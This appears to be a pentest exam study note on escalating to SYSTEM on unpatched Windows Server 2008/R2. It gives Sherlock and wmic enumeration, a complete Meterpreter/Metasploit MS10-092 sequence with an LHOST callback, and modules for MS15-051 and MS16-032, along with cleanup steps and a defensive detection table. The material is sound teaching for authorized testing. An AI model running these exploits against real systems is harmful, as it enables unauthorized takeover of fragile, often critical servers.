# 11 — Legacy Windows Server (2008/2008 R2)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Encountering Windows Server 2008 or 2008 R2 (EOL January 14, 2020).
>
> **FLOW:** ENUMERATE PATCHES (`wmic`/`Sherlock`) → GET STABLE SHELL → MIGRATE TO x64 PROCESS → EXPLOIT LOCAL PE → SYSTEM
>
> **PRIMARY CHECKS:** `wmic qfe`, `Sherlock.ps1`, `meterpreter migrate`, `ms10_092_schelevator`
>
> **GOAL:** Safely exploit unpatched local privilege escalation vulnerabilities (like the Task Scheduler XML flaw) to gain `NT AUTHORITY\SYSTEM` access on legacy, often mission-critical, systems.

---

## 🎯 OBJECTIVE

Identify and exploit unpatched legacy Windows Server 2008/2008 R2 systems. These systems lack modern security mitigations (Credential Guard, Device Guard, robust AppLocker) and are frequently vulnerable to well-known, easily exploitable local privilege escalation flaws. 

> [!WARNING]  
> Legacy systems in medical, utility, or government environments are often **mission-critical and fragile**. Avoid untested kernel exploits that may cause a Blue Screen of Death (BSOD).

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Sherlock.ps1 (Automated local vulnerability suggester)
Set-ExecutionPolicy Bypass -Scope Process
Import-Module .\Sherlock.ps1
Find-AllVulns
```

```bash
# Windows-Exploit-Suggester (Attack Machine)
# 1. Save systeminfo output from target to a file
# 2. Run against an updated Microsoft vulnerability database
python3 windows-exploit-suggester.py --database 2020-01-01-mssb.xls --systeminfo systeminfo.txt
```

## Manual

### Patch Level Enumeration

```cmd
# Check installed hotfixes via WMI
wmic qfe

# Look at the InstallDate. If it's years old, the system is likely highly vulnerable.
```

> [!CHECK]  
> **Look for:**
> - Missing patches for MS10-092, MS15-051, MS16-032.
> - Architecture: Check if the OS is x64 (`wmic os get OSArchitecture`). This dictates payload and exploit selection.

---

# 🧭 02 — DECISION TREE

```text
                     LEGACY SERVER 2008 IDENTIFIED
                          │
                          ▼
                 Enumerate Patches (wmic / Sherlock)
                          │
                          ▼
                 Vulnerable to Local PE?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Obtain Stable   Focus on Weak ACLs /
              Shell (Meterpreter)  Misconfigurations
                    │
                    ▼
              Is OS x64?
                    │           │
                   YES          NO (x86)
                    │           │
                    ▼           ▼
              Migrate to x64  Run Exploit Directly
              Process (e.g., explorer.exe)
                    │
                    ▼
              Execute Local Exploit
              (e.g., MS10-092)
                    │
                    ▼
              Verify SYSTEM Access
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — MS10-092 Task Scheduler XML Privilege Escalation

> [!WHEN]  
> `Sherlock` or manual analysis indicates the system is vulnerable to MS10-092 (CVE-2010-3338 / CVE-2010-3888).

### CHECK
Verify the target architecture. If it is x64, your Meterpreter session **must** be migrated to a 64-bit process, or the exploit will fail.

```cmd
meterpreter > sysinfo
# Check Architecture: x64

meterpreter > ps
# Find an x64 process owned by the current user (e.g., explorer.exe, conhost.exe, taskhost.exe)
```

### EXPLOIT
```text
# 1. Migrate to a stable x64 process
meterpreter > migrate <PID_of_x64_process>
[*] Migrating from 2268 to 2796...
[*] Migration completed successfully.

# 2. Background the session
meterpreter > background

# 3. Load the Metasploit module
msf6 > use exploit/windows/local/ms10_092_schelevator
msf6 exploit(windows/local/ms10_092_schelevator) > set SESSION 1
msf6 exploit(windows/local/ms10_092_schelevator) > set LHOST 172.16.5.200
msf6 exploit(windows/local/ms10_092_schelevator) > set LPORT 4443

# 4. Execute the exploit
msf6 exploit(windows/local/ms10_092_schelevator) > exploit
```

### HOW IT WORKS
The exploit creates a scheduled task, reads the task's XML file, modifies the XML to inject a payload, and then triggers the task to run with `SYSTEM` privileges.

---

## Attack Vector 2 — Alternative Legacy Local Exploits

> [!WHEN]  
> MS10-092 is patched or fails.

### EXPLOIT
Based on `Sherlock` output, other common viable targets for Server 2008 R2 include:
- **MS15-051** (`win32k.sys`): `use exploit/windows/local/ms15_051_client_copy_image`
- **MS16-032** (Secondary Logon Handle): `use exploit/windows/local/ms16_032_secondary_logon_handle_privesc`

> [!WARNING]  
> Kernel exploits (like MS15-051) carry a higher risk of crashing the system (BSOD). Use them only if safer options (like MS10-092) are unavailable, and ideally after discussing risk with the client.

---

# 🧪 04 — VERIFICATION

After exploitation:

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > sysinfo
Computer        : WINLPE-2K8
OS              : Windows 2008 R2 (6.1 Build 7600)
Architecture    : x64
```

> [!SUCCESS]  
> You have successfully escalated to `SYSTEM` on the legacy host.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Metasploit's `ms10_092_schelevator` attempts to clean up the scheduled task automatically, but manual verification is required.

### Action
```cmd
# Verify the malicious task was deleted
schtasks /query /tn <TASKNAME_USED_BY_EXPLOIT>

# Remove any manually dropped payloads (e.g., from smb_delivery)
del C:\Windows\Temp\*.exe
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LEGACY SERVER 2008 ESCALATION
│
├── Enumerate Patches (wmic qfe / Sherlock)
├── Identify Vulnerability (e.g., MS10-092)
├── Obtain Meterpreter Shell
├── CRITICAL: Migrate to x64 Process (if OS is x64)
├── Execute Local Exploit Module
└── Verify SYSTEM → Cleanup Task
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Patches|`wmic qfe`|
|Auto-Suggest|`Import-Module .\Sherlock.ps1; Find-AllVulns`|
|Check Arch|`wmic os get OSArchitecture`|
|Migrate Process|`meterpreter > migrate <PID>`|
|Load MS10-092|`use exploit/windows/local/ms10_092_schelevator`|
|Set Options|`set SESSION 1`, `set LHOST 172.16.5.25`, `set LPORT <PORT>`|
|Verify Access|`meterpreter > getuid`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Patch Evasion|Vulnerability scanners flagging missing KBs|Apply patches; if impossible, implement strict network segmentation|
|Scheduled Task Abuse|Event ID 4698 (Scheduled task created) / 4702 (Modified)|Monitor for task creation by non-admin accounts|
|Process Migration|Unusual parent-child process relationships; EDR alerts|Deploy modern EDR; restrict execution of unknown binaries|
|Legacy OS Risk|Asset management audits|Decommission EOL systems; purchase Extended Security Updates (ESU) if absolutely necessary|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Legacy does not mean low-risk; it often means high-impact.** A compromised Windows Server 2008 running critical medical or industrial software can have catastrophic real-world consequences. Always prioritize stable, user-mode exploits (like MS10-092) over kernel-level exploits, and **always migrate to a 64-bit process** before running x64 local exploits in Meterpreter.

> [!TLDR]  
> **1. Enumerate Patches → 2. Get Shell → 3. Migrate to x64 → 4. Exploit (MS10-092) → 5. Verify SYSTEM → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

